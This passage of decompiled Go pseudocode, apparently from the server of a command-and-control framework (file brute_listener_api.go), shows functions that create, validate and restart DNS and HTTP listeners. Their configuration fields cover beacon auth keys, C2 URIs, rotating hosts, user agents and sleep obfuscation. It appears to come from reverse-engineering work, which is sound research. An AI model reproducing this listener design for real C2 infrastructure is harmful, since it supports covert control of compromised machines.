    }
    v289[1] = v290;
    v292 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "auth_count", 10);
    *v292 = &RTYPE_int;
    if ( dword_B89DB0 != 0 )
    {
      v293 = (void *)v292[1];
      *runtime.gcWriteBarrier1() = v293;
    }
    v292[1] = &unk_90EFC0;
  }
  if ( v350 != 0 )
  {
    v413 = runtime.convTstring(v387, v350);
    v295 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "host", 4);
    *v295 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v297 = runtime.gcWriteBarrier2();
      v296 = v413;
      *v297 = (void *)v413;
      v297[1] = (void *)v295[1];
    }
    else
    {
      v296 = v413;
    }
    v295[1] = v296;
  }
  else
  {
    v413 = runtime.convTstring(v400, v357);
    v298 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "host", 4);
    *v298 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v300 = runtime.gcWriteBarrier2();
      v299 = v413;
      *v300 = (void *)v413;
      v300[1] = (void *)v298[1];
    }
    else
    {
      v299 = v413;
    }
    v298[1] = v299;
  }
  v301 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v394, "c2_authkeys", 11);
  if ( (RTYPE *)*v301 != &`RTYPE_[]string` )
    runtime.panicdottypeE(*v301, &`RTYPE_[]string`, &`RTYPE_interface {}`);
  if ( *(_QWORD *)(v301[1] + 8LL) != 0 )
  {
    v302 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v394, "c2_authkeys", 11);
    if ( (RTYPE *)*v302 != &`RTYPE_[]string` )
      runtime.panicdottypeE(*v302, &`RTYPE_[]string`, &`RTYPE_interface {}`);
    v303 = v302[1];
    if ( *(_QWORD *)(v303 + 8) == 0 )
      runtime.panicIndex(0, &`RTYPE_[]string`, 0);
    v413 = runtime.convTstring(**(_QWORD **)v303, *(_QWORD *)(*(_QWORD *)v303 + 8LL));
    v304 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "c2_auth", 7);
    *v304 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v306 = runtime.gcWriteBarrier2();
      v305 = v413;
      *v306 = (void *)v413;
      v306[1] = (void *)v304[1];
    }
    else
    {
      v305 = v413;
    }
    v304[1] = v305;
  }
  v307 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v414, "listener", 8);
  if ( (RTYPE *)*v307 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v307, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v445 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v307[1], "request_headers", 15);
  if ( v445._1 != 0 )
  {
    v346 = *(_QWORD *)v445._0;
    v379 = *(void **)(v445._0 + 8LL);
    v308 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "request_headers", 15);
    *v308 = v346;
    if ( dword_B89DB0 != 0 )
    {
      v310 = runtime.gcWriteBarrier2();
      v309 = v379;
      *v310 = v379;
      v310[1] = (void *)v308[1];
    }
    else
    {
      v309 = v379;
    }
    v308[1] = v309;
    v311 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "request_headers", 15);
    *v311 = v346;
    if ( dword_B89DB0 != 0 )
    {
      v313 = runtime.gcWriteBarrier2();
      v312 = v379;
      *v313 = v379;
      v313[1] = (void *)v311[1];
    }
    else
    {
      v312 = v379;
    }
    v311[1] = v312;
  }
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v314 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v393, v354);
  *v314 = &`RTYPE_map[string]interface {}`;
  if ( dword_B89DB0 != 0 )
  {
    v316 = runtime.gcWriteBarrier2();
    v315 = v394;
    *v316 = (void *)v394;
    v316[1] = (void *)v314[1];
  }
  else
  {
    v315 = v394;
  }
  v314[1] = v315;
  v317 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v393, v354);
  *v317 = &`RTYPE_map[string]interface {}`;
  if ( dword_B89DB0 != 0 )
  {
    v319 = runtime.gcWriteBarrier2();
    v318 = v392;
    *v319 = (void *)v392;
    v319[1] = (void *)v317[1];
  }
  else
  {
    v318 = v392;
  }
  v317[1] = v318;
  v320 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v320 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v320);
  v428 = ($7DBBCC5537056A1186088FA923893621 *)runtime.newobject(&RTYPE_$7DBBCC5537056A1186088FA923893621);
  v428->.F = (uintptr)main.br_creatednslistener.func1;
  if ( dword_B89DB0 != 0 )
  {
    v322 = runtime.gcWriteBarrier1();
    v321 = (void *)v394;
    *v322 = (void *)v394;
  }
  else
  {
    v321 = (void *)v394;
  }
  v428->.autotmp_131 = v321;
  v428->.autotmp_132.len = v354;
  if ( dword_B89DB0 != 0 )
  {
    v324 = runtime.gcWriteBarrier1();
    v323 = (uint8 *)v393;
    *v324 = (void *)v393;
  }
  else
  {
    v323 = (uint8 *)v393;
  }
  v428->.autotmp_132.str = v323;
  runtime.newproc(v428);
  v416 = 0;
  v417 = 0;
  v418 = 0;
  v325 = runtime.convTstring(v420, v422);
  *(_QWORD *)&v416 = &RTYPE_string;
  *((_QWORD *)&v416 + 1) = v325;
  v326 = runtime.convTstring(v400, v357);
  *(_QWORD *)&v417 = &RTYPE_string;
  *((_QWORD *)&v417 + 1) = v326;
  v327 = runtime.convTstring(v389, v351);
  *(_QWORD *)&v418 = &RTYPE_string;
  *((_QWORD *)&v418 + 1) = v327;
  v446 = fmt.Sprintf("Listener started by %s => %s:%s", 31, &v416, 3, 3);
  v373 = v446._1;
  v412 = (uint8 *)v446._0;
  v429 = (`struct { F uintptr; .autotmp_133 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_133 string }`);
  v429->.F = (uintptr)main.br_creatednslistener.func2;
  v429->.autotmp_133.len = v373;
  if ( dword_B89DB0 != 0 )
  {
    v329 = runtime.gcWriteBarrier1();
    v328 = v412;
    *v329 = v412;
  }
  else
  {
    v328 = v412;
  }
  v429->.autotmp_133.str = v328;
  runtime.newproc(v429);
  return runtime.newproc(off_8956D8);
}


/* ---- main.br_creatednslistener.func1  @ ./brute_listener_api.go:597  ---- */


/* ---- main.br_creatednslistener.func2  @ ./brute_listener_api.go:598  ---- */


/* ---- main.verify_http_listener_fields  @ ./brute_listener_api.go:605  ---- */
// main.verify_http_listener_fields
_BOOL8 __golang main.verify_http_listener_fields(__int64 a1)
{
  __int64 v1; // r14
  RTYPE *v2; // rdx
  bool v3; // zf
  __int64 v4; // rdx
  __int64 v5; // rbx
  __int64 v7; // rdx
  RTYPE *v8; // rdx
  _QWORD *v9; // rsi
  __int64 v10; // rbx
  RTYPE *v11; // rax
  __int64 v12; // r10
  _QWORD *v13; // rax
  __int64 v14; // rbx
  __int64 v15; // rbx
  RTYPE *v16; // [rsp+30h] [rbp-A0h]
  RTYPE *v17; // [rsp+38h] [rbp-98h]
  _QWORD *v18; // [rsp+40h] [rbp-90h]
  _QWORD *v19; // [rsp+48h] [rbp-88h]
  __int64 v20; // [rsp+50h] [rbp-80h]
  _QWORD v21[2]; // [rsp+58h] [rbp-78h] BYREF
  _QWORD v22[13]; // [rsp+68h] [rbp-68h] BYREF
  __int64 v23; // [rsp+D8h] [rbp+8h]
  __QWORD__BYTE v24; // 0:kr00_16.16
  __QWORD__BYTE v25; // 0:kr10_16.16
  __QWORD__BYTE v26; // 0:kr20_16.16
  __QWORD__BYTE v27; // 0:kr30_16.16
  __QWORD__BYTE v28; // 0:kr40_16.16
  __QWORD__BYTE v29; // 0:kr50_16.16
  __QWORD__BYTE v30; // 0:kr60_16.16
  __QWORD__BYTE v31; // 0:kr70_16.16
  __QWORD__BYTE v32; // 0:kr80_16.16
  __QWORD__BYTE v33; // 0:kr90_16.16
  __QWORD__BYTE v34; // 0:krA0_16.16
  __QWORD__BYTE v35; // 0:krB0_16.16
  __QWORD__BYTE v36; // 0:krD0_16.16
  __QWORD__BYTE v37; // 0:krE0_16.16
  __QWORD__BYTE v38; // 0:krF0_16.16
  __QWORD__BYTE v39; // 0:kr100_16.16

  while ( (unsigned __int64)&v22[5] <= *(_QWORD *)(v1 + 16) )
  {
    v23 = a1;
    runtime.morestack_noctxt(a1);
    a1 = v23;
  }
  v24 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, a1, "listener", 8);
  if ( v24._1 == 0 )
    return false;
  v2 = *(RTYPE **)v24._0;
  if ( *(_QWORD *)v24._0 == 0 )
    return false;
  v3 = v2 == &`RTYPE_map[string]interface {}`;
  if ( v2 == &`RTYPE_map[string]interface {}` )
    v4 = *(_QWORD *)(v24._0 + 8LL);
  else
    v4 = 0;
  if ( !v3 || v4 == 0 )
    return false;
  v20 = v4;
  v25 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v4, "host", 4);
  if ( v25._1 == 0 || *(_QWORD *)v25._0 == 0 )
    return false;
  v26 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "port", 4);
  if ( v26._1 == 0 || *(_QWORD *)v26._0 == 0 )
    return false;
  v18 = *(_QWORD **)(v26._0 + 8LL);
  v16 = *(RTYPE **)v26._0;
  v27 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "os_type", 7);
  if ( v27._1 == 0 || *(_QWORD *)v27._0 == 0 )
    return false;
  v28 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "die_offline", 11);
  if ( v28._1 == 0 || *(_QWORD *)v28._0 == 0 )
    return false;
  v29 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, &unk_84C0FF, 3);
  if ( v29._1 == 0 || *(_QWORD *)v29._0 == 0 )
    return false;
  v30 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "c2_uri", 6);
  if ( v30._1 == 0 || *(_QWORD *)v30._0 == 0 )
    return false;
  v31 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "listener_name", 13);
  if ( v31._1 == 0 || *(_QWORD *)v31._0 == 0 )
    return false;
  v19 = *(_QWORD **)(v31._0 + 8LL);
  v17 = *(RTYPE **)v31._0;
  v32 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "is_random", 9);
  if ( v32._1 == 0 || *(_QWORD *)v32._0 == 0 )
    return false;
  v33 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "c2_authkeys", 11);
  if ( v33._1 == 0 || *(_QWORD *)v33._0 == 0 )
    return false;
  v34 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "auth_count", 10);
  if ( v34._1 == 0 || *(_QWORD *)v34._0 == 0 )
    return false;
  v35 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "auth_type", 9);
  if ( v35._1 == 0 || *(_QWORD *)v35._0 == 0 )
    return false;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  if ( v17 != &RTYPE_string )
    runtime.panicdottypeE(v17, &RTYPE_string, &`RTYPE_interface {}`);
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, *v19, v19[1])._1 != 0 )
  {
    v5 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v5 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v5);
    return false;
  }
  else
  {
    if ( qword_B59100 != 0 )
      v7 = *(_QWORD *)qword_B59100;
    else
      v7 = 0;
    if ( v7 != 0 )
    {
      memset(v22, 0, 96);
      runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B59100, v22);
      v8 = v16;
      v9 = v18;
      while ( v22[0] != 0 )
      {
        v10 = *(_QWORD *)(v22[1] + 8LL);
        if ( v8 != &RTYPE_string )
          runtime.panicdottypeE(v8, &RTYPE_string, &`RTYPE_interface {}`);
        v11 = *(RTYPE **)v22[1];
        v12 = v9[1];
        v21[0] = *v9;
        v21[1] = v12;
        if ( v11 != &`RTYPE_map[string]interface {}` )
          runtime.panicdottypeE(v11, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
        v13 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v10, "port", 4);
        if ( (RTYPE *)*v13 == &RTYPE_string && (unsigned __int8)runtime.efaceeq(*v13, v13[1], v21) != 0 )
        {
          v14 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
          if ( (_DWORD)v14 != 0 )
            `sync.(*Mutex).unlockSlow`(&stru_B898E8, v14);
          return false;
        }
        runtime.mapiternext(v22);
        v8 = v16;
        v9 = v18;
      }
    }
    v15 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v15 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v15);
    v36 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "rotational_host", 15);
    if ( v36._1 != 0 && *(_QWORD *)v36._0 != 0 )
    {
      v37 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "useragent", 9);
      if ( v37._1 != 0 && *(_QWORD *)v37._0 != 0 )
      {
        v38 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "obfsleep", 8);
        if ( v38._1 != 0 && *(_QWORD *)v38._0 != 0 )
        {
          v39 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "data_encoding", 13);
          return v39._1 != 0 && *(_QWORD *)v39._0 != 0;
        }
        else
        {
          return false;
        }
      }
      else
      {
        return false;
      }
    }
    else
    {
      return false;
    }
  }
}


/* ---- main.br_restartlistener  @ ./brute_listener_api.go:711  ---- */
// main.br_restartlistener
__int64 __golang main.br_restartlistener(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        __int64 a4,
        __int64 a5,
        __int64 a6,
        __int64 a7)
{
  __int64 v7; // r14
  _QWORD *v8; // rax
  void *v9; // rdx
  _QWORD *v10; // rax
  void *v11; // rcx
  _QWORD *v12; // rax
  __int64 v13; // rdx
  void **v14; // r11
  __int64 v15; // rax
  __int64 v16; // rsi
  __int64 *v17; // rcx
  __int64 v18; // rsi
  __int64 v19; // rcx
  _QWORD *v20; // rax
  void *v21; // rcx
  _QWORD *v22; // rax
  __int64 v23; // rdx
  void **v24; // r11
  __int64 *v25; // rdx
  __int64 v26; // r8
  __int64 v27; // rdx
  __int64 v29; // [rsp+0h] [rbp-48h]
  __int64 v30; // [rsp+8h] [rbp-40h]
  __int64 v31; // [rsp+10h] [rbp-38h]
  __int64 v32; // [rsp+18h] [rbp-30h]
  __int64 v33; // [rsp+20h] [rbp-28h]
  __int64 v34; // [rsp+28h] [rbp-20h]
  __int64 v35; // [rsp+28h] [rbp-20h]
  __int64 v36; // [rsp+30h] [rbp-18h]
  __int64 v37; // [rsp+38h] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+48h] [rbp+0h] BYREF
  __int64 v39; // [rsp+50h] [rbp+8h]
  __int64 v40; // [rsp+58h] [rbp+10h]
  __int64 v41; // [rsp+58h] [rbp+10h]
  __int64 v42; // [rsp+60h] [rbp+18h]
  __int64 v43; // [rsp+60h] [rbp+18h]
  __int64 v44; // [rsp+68h] [rbp+20h]
  __int64 v45; // [rsp+68h] [rbp+20h]
  __int64 v46; // [rsp+70h] [rbp+28h]
  __int64 v47; // [rsp+70h] [rbp+28h]
  __int64 v48; // [rsp+78h] [rbp+30h]
  __int64 v49; // [rsp+80h] [rbp+38h]
  __QWORD__BYTE v50; // 0:kr00_16.16
  __QWORD__BYTE v51; // 0:kr10_16.16

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v7 + 16) )
  {
    v39 = a1;
    v41 = a2;
    v43 = a3;
    v45 = a4;
    v47 = a5;
    v48 = a6;
    v49 = a7;
    runtime.morestack_noctxt(a1);
    a1 = v39;
    a2 = v41;
    a3 = v43;
    a4 = v45;
    a5 = v47;
    a6 = v48;
    a7 = v49;
  }
  v46 = a5;
  v44 = a4;
  v37 = a7;
  v42 = a3;
  v40 = a2;
  v30 = a1;
  v36 = a6;
  v31 = runtime.makemap_small(a1);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v31, "access", 6);
  *v8 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v9 = (void *)v8[1];
    *runtime.gcWriteBarrier1() = v9;
  }
  v8[1] = &unk_B2D6C8;
  v10 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v31, "status", 6);
  *v10 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v11 = (void *)v10[1];
    *runtime.gcWriteBarrier1() = v11;
  }
  v10[1] = &unk_B2D6C0;
  v34 = runtime.convT64(v30);
  v12 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v31, "task", 4);
  *v12 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v14 = runtime.gcWriteBarrier2();
    v13 = v34;
    *v14 = (void *)v34;
    v14[1] = (void *)v12[1];
  }
  else
  {
    v13 = v34;
  }
  v12[1] = v13;
  v15 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v37, "listener", 8);
  if ( *(RTYPE **)v15 == &`RTYPE_map[string]interface {}` )
    v16 = *(_QWORD *)(v15 + 8);
  else
    v16 = 0;
  if ( *(RTYPE **)v15 == &`RTYPE_map[string]interface {}` )
  {
    v50 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v16, "listener_name", 13);
    if ( v50._1 != 0 )
    {
      if ( *(RTYPE **)v50._0 == &RTYPE_string )
      {
        v17 = *(__int64 **)(v50._0 + 8LL);
        v18 = *v17;
        v19 = v17[1];
      }
      else
      {
        v19 = 0;
        v18 = 0;
      }
      if ( *(RTYPE **)v50._0 == &RTYPE_string )
      {
        v29 = v19;
        v32 = v18;
        v33 = runtime.makemap_small(v50._0);
        v20 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v33, "task", 4);
        *v20 = &RTYPE_int;
        if ( dword_B89DB0 != 0 )
        {
          v21 = (void *)v20[1];
          *runtime.gcWriteBarrier1() = v21;
        }
        v20[1] = &unk_910AE8;
        v35 = runtime.convTstring(v32, v29);
        v22 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v33, "listener", 8);
        *v22 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v24 = runtime.gcWriteBarrier2();
          v23 = v35;
          *v24 = (void *)v35;
          v24[1] = (void *)v22[1];
        }
        else
        {
          v23 = v35;
        }
        v22[1] = v23;
        main.br_stoplistener(7, v40, v42, v44, v46, v36, v33);
        v51 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v37, "type", 4);
        if ( v51._1 != 0 )
        {
          if ( *(RTYPE **)v51._0 == &RTYPE_string )
          {
            v25 = *(__int64 **)(v51._0 + 8LL);
            v26 = *v25;
            v27 = v25[1];
          }
          else
          {
            v26 = 0;
            v27 = 0;
          }
          if ( *(RTYPE **)v51._0 == &RTYPE_string )
          {
            if ( v27 == 3 && *(_WORD *)v26 == 28516 && *(_BYTE *)(v26 + 2) == 104 )
              main.br_creatednslistener(6, v40, v42, v36, v37);
            else
              main.br_createhttplistener(6, v40, v42, v36, v37);
          }
        }
      }
    }
  }
  return main.write_websocket(v36, v31);
}


/* ---- main.br_createhttplistener  @ ./brute_listener_api.go:742  ---- */
// main.br_createhttplistener
__int64 __golang main.br_createhttplistener(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        `github.com/gorilla/websocket.Conn` *a4,
        __int64 a5)
{
  __int64 v5; // r14
  _QWORD *v6; // rax
  void *v7; // rdx
  _QWORD *v8; // rax
  void *v9; // rcx
  _QWORD *v10; // rax
  __int64 v11; // rdx
  void **v12; // r11
  _QWORD *v13; // rax
  _QWORD *v14; // rax
  __int64 v15; // rdx
  __int64 v16; // rbx
  _QWORD *v17; // rax
  __int64 *v18; // rdx
  __int64 v19; // rsi
  __int64 v20; // rdx
  _QWORD *v21; // rax
  __int64 *v22; // rdx
  __int64 v23; // rsi
  __int64 v24; // rdx
  _QWORD *v25; // rax
  __int64 *v26; // rdx
  __int64 v27; // rsi
  __int64 v28; // rdx
  _QWORD *v29; // rax
  __int64 *v30; // rdx
  __int64 v31; // rsi
  __int64 v32; // rdx
  _QWORD *v33; // rax
  __int64 *v34; // rdx
  __int64 v35; // rsi
  __int64 v36; // rdx
  _QWORD *v37; // rax
  __int64 *v38; // rdx
  __int64 v39; // rsi
  __int64 v40; // rdx
  _QWORD *v41; // rax
  __int64 *v42; // rdx
  __int64 v43; // rsi
  __int64 v44; // rdx
  __int64 v45; // rdx
  __int64 v46; // rax
  __int64 v47; // rdx
  __int64 v48; // rax
  __int64 v49; // rdx
  __int64 v50; // rax
  __int64 *v51; // rax
  __int64 *v52; // rax
  __int64 v53; // rax
  __int64 v54; // rax
  __int64 v55; // rax
  __int64 v56; // rax
  __int64 v57; // rax
  __int64 v58; // rbx
  __int64 v59; // rcx
  _QWORD *v60; // rax
  __int64 v61; // r12
  void **v62; // r11
  _QWORD *v63; // rax
  __int64 v64; // rdx
  void **v65; // r11
  _QWORD *v66; // rax
  __int64 v67; // rdx
  void **v68; // r11
  _QWORD *v69; // rax
  void *v70; // rsi
  _QWORD *v71; // rax
  __int64 v72; // rsi
  void **v73; // r11
  _QWORD *v74; // rax
  void *v75; // rsi
  _QWORD *v76; // rax
  void *v77; // rcx
  _QWORD *v78; // rax
  __int64 v79; // rdx
  void **v80; // r11
  _QWORD *v81; // rax
  __int64 v82; // rdx
  void **v83; // r11
  _QWORD *v84; // rax
  void *v85; // rcx
  _QWORD *v86; // rax
  __int64 v87; // rdx
  void **v88; // r11
  _QWORD *v89; // rax
  __int64 v90; // rdx
  void **v91; // r11
  _QWORD *v92; // rax
  __int64 v93; // rdx
  void **v94; // r11
  _QWORD *v95; // rax
  __int64 v96; // rdx
  void **v97; // r11
  _QWORD *v98; // rax
  __int64 v99; // rdx
  void **v100; // r11
  _QWORD *v101; // rax
  __int64 v102; // rcx
  void **v103; // r11
  _QWORD *v104; // rax
  __int64 v105; // rdx
  void **v106; // r11
  _QWORD *v107; // rax
  void *v108; // rsi
  _QWORD *v109; // rax
  void *v110; // rcx
  _QWORD *v111; // rax
  __int64 v112; // rdx
  void **v113; // r11
  _QWORD *v114; // rax
  void *v115; // rcx
  _QWORD *v116; // rax
  __int64 v117; // rdx
  void **v118; // r11
  _QWORD *v119; // rax
  __int64 v120; // rdx
  void **v121; // r11
  _QWORD *v122; // rax
  __int64 v123; // rdx
  void **v124; // r11
  _QWORD *v125; // rax
  __int64 v126; // rdx
  void **v127; // r11
  _QWORD *v128; // rax
  __int64 v129; // rdx
  void **v130; // r11
  _QWORD *v131; // rax
  __int64 v132; // rdx
  void **v133; // r11
  _QWORD *v134; // rax
  __int64 v135; // rdx
  void **v136; // r11
  _QWORD *v137; // rax
  __int64 v138; // rdx
  void **v139; // r11
  _QWORD *v140; // rax
  __int64 v141; // rdx
  void **v142; // r11
  _QWORD *v143; // rax
  __int64 v144; // rdx
  void **v145; // r11
  _QWORD *v146; // rax
  __int64 v147; // rdx
  void **v148; // r11
  _QWORD *v149; // rax
  __int64 v150; // rdx
  void **v151; // r11
  _QWORD *v152; // rax
  __int64 v153; // rdx
  void **v154; // r11
  _QWORD *v155; // rax
  __int64 v156; // rdx
  void **v157; // r11
  _QWORD *v158; // rax
  __int64 v159; // rdx
  void **v160; // r11
  _QWORD *v161; // rax
  __int64 v162; // rdx
  void **v163; // r11
  _QWORD *v164; // rax
  __int64 v165; // rdx
  void **v166; // r11
  _QWORD *v167; // rax
  __int64 v168; // rdx
  void **v169; // r11
  _QWORD *v170; // rax
  __int64 v171; // rdx
  void **v172; // r11
  _QWORD *v173; // rax
  __int64 v174; // rdx
  void **v175; // r11
  _QWORD *v176; // rax
  __int64 v177; // rdx
  void **v178; // r11
  _QWORD *v179; // rax
  __int64 v180; // rdx
  void **v181; // r11
  _QWORD *v182; // rax
  __int64 v183; // rdx
  void **v184; // r11
  _QWORD *v185; // rax
  __int64 v186; // rdx
  void **v187; // r11
  _QWORD *v188; // rax
  __int64 v189; // rdx
  void **v190; // r11
  __int64 v191; // rax
  _QWORD *v192; // rax
  __int64 v193; // rdx
  void **v194; // r11
  _QWORD *v195; // rax
  __int64 v196; // rdx
  void **v197; // r11
  _QWORD *v198; // rax
  __int64 v199; // rdx
  void **v200; // r11
  _QWORD *v201; // rax
  __int64 v202; // rdx
  void **v203; // r11
  _QWORD *v204; // rax
  __int64 v205; // rdx
  void **v206; // r11
  _QWORD *v207; // rax
  __int64 v208; // rdx
  void **v209; // r11
  _QWORD *v210; // rax
  __int64 v211; // rdx
  void **v212; // r11
  _QWORD *v213; // rax
  __int64 v214; // rdx
  void **v215; // r11
  RTYPE *v216; // rsi
  _QWORD *v217; // rax
  __int64 v218; // rdx
  void **v219; // r11
  _QWORD *v220; // rax
  __int64 v221; // rdx
  void **v222; // r11
  _QWORD *v223; // rax
  __int64 v224; // rdx
  void **v225; // r11
  __int64 v226; // rdx
  void **v227; // r11
  __int64 v228; // rax
  __int64 v229; // rcx
  void *v230; // rax
  __int64 v231; // rbx
  __int64 v232; // rcx
  _QWORD *v233; // rax
  __int64 v234; // rdx
  void **v235; // r11
  _QWORD *v236; // rax
  __int64 v237; // rdx
  void **v238; // r11
  __int64 v239; // rax
  unsigned __int64 v240; // rbx
  uint8 *v241; // rdx
  void **v242; // r11
  _QWORD *v243; // rax
  __int64 v244; // rsi
  void **v245; // r11
  _QWORD *v246; // rax
  void *v247; // rdx
  void **v248; // rax
  __int64 v249; // rbx
  `[1]string` *v250; // rbx
  void *v251; // rdx
  _QWORD *v252; // rax
  __int64 v253; // rsi
  void **v254; // r11
  _QWORD *v255; // rax
  void *v256; // rdx
  __int64 v258; // rax
  _QWORD *v259; // rax
  __int64 v260; // rdx
  void **v261; // r11
  __int64 v262; // rax
  _QWORD *v263; // rax
  __int64 v264; // rdx
  void **v265; // r11
  __int64 v266; // rax
  _QWORD *v267; // rax
  __int64 v268; // rdx
  void **v269; // r11
  __int64 v270; // rax
  _QWORD *v271; // rax
  __int64 v272; // rdx
  void **v273; // r11
  __int64 v274; // rax
  _QWORD *v275; // rax
  __int64 v276; // rdx
  void **v277; // r11
  __int64 v278; // rax
  _QWORD *v279; // rax
  __int64 v280; // rdx
  void **v281; // r11
  __int64 v282; // rax
  _QWORD *v283; // rax
  __int64 v284; // rdx
  void **v285; // r11
  __int64 v286; // rax
  _QWORD *v287; // rax
  __int64 v288; // rdx
  void **v289; // r11
  __int64 v290; // rax
  _QWORD *v291; // rax
  __int64 v292; // rdx
  void **v293; // r11
  __int64 v294; // rax
  _QWORD *v295; // rax
  __int64 v296; // rdx
  void **v297; // r11
  _QWORD *v298; // rax
  __int64 v299; // rdx
  void **v300; // r11
  _QWORD *v301; // rax
  __int64 v302; // rdx
  void **v303; // r11
  _QWORD *v304; // rax
  _QWORD *v305; // rax
  __int64 v306; // rdx
  _QWORD *v307; // rax
  __int64 v308; // rdx
  void **v309; // r11
  _QWORD *v310; // rax
  RTYPE *v311; // rdx
  RTYPE *v312; // rbx
  RTYPE **v313; // rax
  RTYPE *v314; // rsi
  void **v315; // r11
  RTYPE **v316; // rax
  RTYPE *v317; // rdx
  void **v318; // r11
  _QWORD *v319; // rax
  RTYPE *v320; // rdx
  RTYPE *v321; // rbx
  RTYPE **v322; // rax
  RTYPE *v323; // rdx
  void **v324; // r11
  _QWORD *v325; // rax
  __int64 v326; // rsi
  void **v327; // r11
  _QWORD *v328; // rax
  __int64 v329; // rcx
  void **v330; // r11
  __int64 v331; // rbx
  void *v332; // rcx
  void **v333; // r11
  uint8 *v334; // rcx
  `github.com/gorilla/websocket.Conn` *v335; // rdx
  void **v336; // r11
  __int64 v337; // rax
  __int64 v338; // rax
  __int64 v339; // rax
  uint8 *v340; // rcx
  void **v341; // r11
  __int64 v342; // rax
  unsigned __int64 v343; // rbx
  __int64 v344; // rsi
  __int64 v345; // rdx
  __int64 v346; // rdi
  void **v347; // r11
  _QWORD *v348; // rax
  __int64 v349; // rcx
  void **v350; // r11
  _QWORD *v351; // rax
  __int64 v352; // rdx
  void **v353; // r11
  _QWORD *v354; // rax
  unsigned __int8 v355; // [rsp+0h] [rbp-242h]
  unsigned __int8 v356; // [rsp+1h] [rbp-241h]
  __int64 v357; // [rsp+2h] [rbp-240h]
  RTYPE *v358; // [rsp+Ah] [rbp-238h]
  RTYPE *v359; // [rsp+12h] [rbp-230h]
  RTYPE *v360; // [rsp+1Ah] [rbp-228h]
  RTYPE *v361; // [rsp+22h] [rbp-220h]
  __int64 v362; // [rsp+2Ah] [rbp-218h]
  __int64 v363; // [rsp+32h] [rbp-210h]
  __int64 v364; // [rsp+3Ah] [rbp-208h]
  __int64 v365; // [rsp+42h] [rbp-200h] BYREF
